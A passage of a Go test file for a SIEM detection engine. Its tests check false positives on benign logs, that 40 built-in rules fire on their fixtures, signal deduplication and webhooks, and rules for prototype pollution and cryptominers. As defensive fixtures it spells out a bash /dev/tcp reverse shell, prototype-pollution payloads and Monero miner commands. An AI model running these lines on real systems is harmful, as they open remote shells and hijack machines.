		{TenantID: "tenant-benign", Seq: 8, Timestamp: 1_700_000_007_000_000_000, Service: "storefront-web", Host: "ecs-2", Severity: "INFO", Body: "GET /_next/image?url=%2Fhero.webp&w=640&q=75 200", Attrs: map[string]string{"http.target": "/_next/image?url=%2Fhero.webp&w=640&q=75"}},
	}
	benignSpans := []model.SpanRecord{
		{TenantID: "tenant-benign", Seq: 10, Timestamp: 1_700_000_000_000_000_000, DurationNS: int64(18 * time.Millisecond), TraceID: "tr-benign-1", SpanID: "sp-1", Service: "api-gateway", Operation: "GET /api/v1/items", StatusCode: "OK", Attrs: map[string]string{"http.status_code": "200", "http.target": "/api/v1/items?limit=25"}},
		{TenantID: "tenant-benign", Seq: 11, Timestamp: 1_700_000_001_000_000_000, DurationNS: int64(5 * time.Millisecond), TraceID: "tr-benign-1", SpanID: "sp-2", Service: "payments-db", Operation: "SELECT orders", StatusCode: "OK", Attrs: map[string]string{"db.statement": "SELECT id, total FROM orders WHERE tenant_id = $1 LIMIT 50", "db.rows_returned": "12"}},
		{TenantID: "tenant-benign", Seq: 12, Timestamp: 1_700_000_002_000_000_000, DurationNS: int64(2 * time.Millisecond), TraceID: "tr-benign-1", SpanID: "sp-3", Service: "elasticache-redis", Operation: "GET session", StatusCode: "OK", Attrs: map[string]string{"db.statement": "GET sess:merch_01"}},
	}
	if s, err := eng.ProcessLogs(ctx, "tenant-benign", benignLogs); err != nil || len(s) != 0 {
		t.Fatalf("expected 0 false positives on benign logs, got %v (err=%v)", s, err)
	}
	if s, err := eng.ProcessSpans(ctx, "tenant-benign", benignSpans); err != nil || len(s) != 0 {
		t.Fatalf("expected 0 false positives on benign spans, got %v (err=%v)", s, err)
	}

	// Verify ALL 40 built-in rules fire on their positive synthetic attack fixtures!
	fixtures := siem.BuiltinRuleTestFixtures()
	if len(fixtures) != 40 {
		t.Fatalf("expected 40 builtin rule fixtures, got %d", len(fixtures))
	}
	for _, fx := range fixtures {
		t.Run(fx.RuleID, func(t *testing.T) {
			var ruleYAML []byte
			for _, r := range rules {
				if r.ID == fx.RuleID {
					ruleYAML = []byte(r.YAMLBody)
					break
				}
			}
			if len(ruleYAML) == 0 {
				t.Fatalf("missing builtin rule %q", fx.RuleID)
			}
			res, err := eng.Replay(ctx, ruleYAML, fx.PositiveLogs, fx.PositiveSpans)
			if err != nil {
				t.Fatalf("Replay positive %s: %v", fx.RuleID, err)
			}
			if !res.Valid || len(res.Signals) == 0 {
				t.Fatalf("expected builtin rule %s to fire on positive fixture, got valid=%v signals=%d diag=%v",
					fx.RuleID, res.Valid, len(res.Signals), strings.Join(res.Diagnostics, "; "))
			}

			negRes, err := eng.Replay(ctx, ruleYAML, fx.NegativeLogs, fx.NegativeSpans)
			if err != nil {
				t.Fatalf("Replay negative %s: %v", fx.RuleID, err)
			}
			if !negRes.Valid || len(negRes.Signals) != 0 {
				t.Fatalf("expected builtin rule %s NOT to fire on negative fixture, got signals=%+v", fx.RuleID, negRes.Signals)
			}
		})
	}
}

func TestBuiltin40RulesLiveProcessPathMatchesReplay(t *testing.T) {
	ctx := context.Background()
	fixtures := siem.BuiltinRuleTestFixtures()
	for idx, fx := range fixtures {
		t.Run(fx.RuleID, func(t *testing.T) {
			eng, _, _ := openTestEngine(t, false, 50000)
			if err := eng.LoadBuiltinRules(); err != nil {
				t.Fatalf("LoadBuiltinRules: %v", err)
			}
			tid := fmt.Sprintf("live-fx-%d", idx)
			var got []model.SecuritySignal
			// Feed spans first if present (e.g. cross-signal sequence step 0), then logs,
			// matching single-batch ingestion on a fresh engine where hasActiveSequences starts false.
			if len(fx.PositiveSpans) > 0 {
				s, err := eng.ProcessSpans(ctx, tid, fx.PositiveSpans)
				if err != nil {
					t.Fatalf("ProcessSpans %s: %v", fx.RuleID, err)
				}
				got = append(got, s...)
			}
			if len(fx.PositiveLogs) > 0 {
				s, err := eng.ProcessLogs(ctx, tid, fx.PositiveLogs)
				if err != nil {
					t.Fatalf("ProcessLogs %s: %v", fx.RuleID, err)
				}
				got = append(got, s...)
			}
			found := false
			for _, sig := range got {
				if sig.RuleID == fx.RuleID {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("live ProcessLogs/ProcessSpans missed builtin rule %s (got %d signals: %+v)", fx.RuleID, len(got), got)
			}
		})
	}
}

func TestConcurrentMultiTenantProcessingAndSignalDedup(t *testing.T) {
	ctx := context.Background()
	eng, _, _ := openTestEngine(t, true, 50000)
	if err := eng.LoadBuiltinRules(); err != nil {
		t.Fatalf("LoadBuiltinRules: %v", err)
	}

	var webhookHits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		webhookHits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	eng.RegisterWebhook("tenant-1", siem.WebhookTarget{
		ID:          "wh-1",
		URL:         srv.URL,
		Secret:      "sec_123",
		MinSeverity: "high",
	})

	baseTS := time.Now().UnixNano()
	// Duplicate reverse shell logs within suppression window for tenant-1 should deduplicate to 1 signal!
	sigs1, err := eng.ProcessLogs(ctx, "tenant-1", []model.LogRecord{
		{Seq: 1, Timestamp: baseTS, Host: "node-a", Service: "sh", Body: "bash -i >& /dev/tcp/198.51.100.7/9001 0>&1"},
		{Seq: 2, Timestamp: baseTS + int64(time.Second), Host: "node-a", Service: "sh", Body: "bash -i >& /dev/tcp/198.51.100.7/9001 0>&1"},
	})
	if err != nil {
		t.Fatalf("ProcessLogs dedup: %v", err)
	}
	if len(sigs1) != 1 {
		t.Fatalf("expected suppression dedup to emit 1 signal, got %d", len(sigs1))
	}
	if webhookHits.Load() != 1 {
		t.Fatalf("expected 1 signed webhook call, got %d", webhookHits.Load())
	}

	// Concurrent multi-tenant ingestion under -race
	errCh := make(chan error, 8)
	for g := 0; g < 8; g++ {
		gid := g
		go func() {
			tid := fmt.Sprintf("race-tenant-%d", gid%3)
			for j := 0; j < 25; j++ {
				ts := baseTS + int64(j)*int64(time.Millisecond)
				if _, err := eng.ProcessLogs(ctx, tid, []model.LogRecord{{
					Seq:       uint64(gid*100 + j + 1),
					Timestamp: ts,
					TraceID:   fmt.Sprintf("tr-%d-%d", gid, j),
					Host:      fmt.Sprintf("host-%d", gid),
					Service:   "api",
					Body:      "Failed password for invalid user guest",
					Attrs:     map[string]string{"src_ip": fmt.Sprintf("203.0.113.%d", (gid*10+j)%250+1)},
				}}); err != nil {
					errCh <- err
					return
				}
				if _, err := eng.ProcessSpans(ctx, tid, []model.SpanRecord{{
					Seq:        uint64(gid*100 + j + 1),
					Timestamp:  ts,
					DurationNS: int64(15 * time.Millisecond),
					TraceID:    fmt.Sprintf("tr-%d-%d", gid, j),
					SpanID:     fmt.Sprintf("sp-%d-%d", gid, j),
					Service:    "api",
					Operation:  "GET /ping",
					StatusCode: "OK",
				}}); err != nil {
					errCh <- err
					return
				}
			}
			errCh <- eng.Checkpoint(ctx, tid)
		}()
	}
	for g := 0; g < 8; g++ {
		if err := <-errCh; err != nil {
			t.Fatalf("concurrent worker error: %v", err)
		}
	}
}

func TestBuiltinProtoPollutionSpanAndCryptominerVariants(t *testing.T) {
	ctx := context.Background()
	eng, _, _ := openTestEngine(t, true, 50000)
	if err := eng.LoadBuiltinRules(); err != nil {
		t.Fatalf("LoadBuiltinRules: %v", err)
	}
	baseTS := time.Date(2026, 11, 29, 9, 0, 0, 0, time.UTC).UnixNano()

	// 1. Rule 022 must fire on constructor.prototype.* log AND __proto__ HTTP query span
	sigsLog22, err := eng.ProcessLogs(ctx, "t-reg", []model.LogRecord{{
		Seq: 1, Timestamp: baseTS, Service: "checkout-api",
		Body: "Unhandled payload assignment constructor.prototype.isAdmin = true",
	}})
	if err != nil {
		t.Fatalf("ProcessLogs rule 022: %v", err)
	}
	found22Log := false
	for _, s := range sigsLog22 {
		if s.RuleID == "siembox-builtin-022-rce-deser-proto-pollution" {
			found22Log = true
		}
	}
	if !found22Log {
		t.Fatalf("expected rule 022 to fire on constructor.prototype.isAdmin log, got %+v", sigsLog22)
	}

	sigsSpan22, err := eng.ProcessSpans(ctx, "t-reg-span", []model.SpanRecord{{
		Seq: 2, Timestamp: baseTS, TraceID: "tr-proto", SpanID: "sp-proto", Service: "storefront-web",
		Operation: "POST /api/settings", StatusCode: "ERROR",
		Attrs: map[string]string{"http.target": "/api/settings?__proto__[isAdmin]=true"},
	}})
	if err != nil {
		t.Fatalf("ProcessSpans rule 022: %v", err)
	}
	found22Span := false
	for _, s := range sigsSpan22 {
		if s.RuleID == "siembox-builtin-022-rce-deser-proto-pollution" {
			found22Span = true
		}
	}
	if !found22Span {
		t.Fatalf("expected rule 022 to fire on __proto__ HTTP target span, got %+v", sigsSpan22)
	}

	// 2. Rule 036 must fire independently on --coin=monero / rx/0 AND mining pool domain without stratum+tcp
	for idx, cmd := range []string{
		"/var/tmp/sysupdate --coin=monero -a rx/0",
		"/dev/shm/worker --url=pool.minexmr.com:4444 -u wallet",
	} {
		tid := fmt.Sprintf("t-miner-%d", idx)
		sigs36, err := eng.ProcessLogs(ctx, tid, []model.LogRecord{{
			Seq: uint64(10 + idx), Timestamp: baseTS, Service: "auditd", Body: cmd,
		}})
		if err != nil {
			t.Fatalf("ProcessLogs rule 036 (%s): %v", cmd, err)
		}
		found36 := false
		for _, s := range sigs36 {
			if s.RuleID == "siembox-builtin-036-cryptominer-stratum" {
				found36 = true
			}
		}
		if !found36 {
			t.Fatalf("expected rule 036 to fire on %q, got %+v", cmd, sigs36)
		}
	}
}
